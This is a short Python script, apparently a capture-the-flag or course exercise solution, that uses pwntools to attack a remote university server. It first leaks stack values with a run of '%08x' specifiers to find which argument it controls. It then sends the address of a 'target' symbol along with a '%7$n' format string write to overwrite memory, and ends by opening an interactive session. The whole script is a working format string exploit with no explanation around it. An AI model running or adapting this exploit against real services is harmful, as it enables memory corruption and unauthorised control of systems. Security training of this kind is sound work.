from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23194

# Step 1 - Verify that the 7th register has 41414141 (we control the 7th register)
s = remote(SERVER, PORT, timeout=9999)
s.sendline(b"AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x")
response = s.recvline()
print(response)
s.close()

# Step 2 - Write to the 7th register
s = remote(SERVER, PORT, timeout=9999)
elf = ELF("04_match_value")
target_address = elf.symbols["target"]
s.sendline(p32(target_address) + b"%323x" + b"%7$n")
s.interactive()
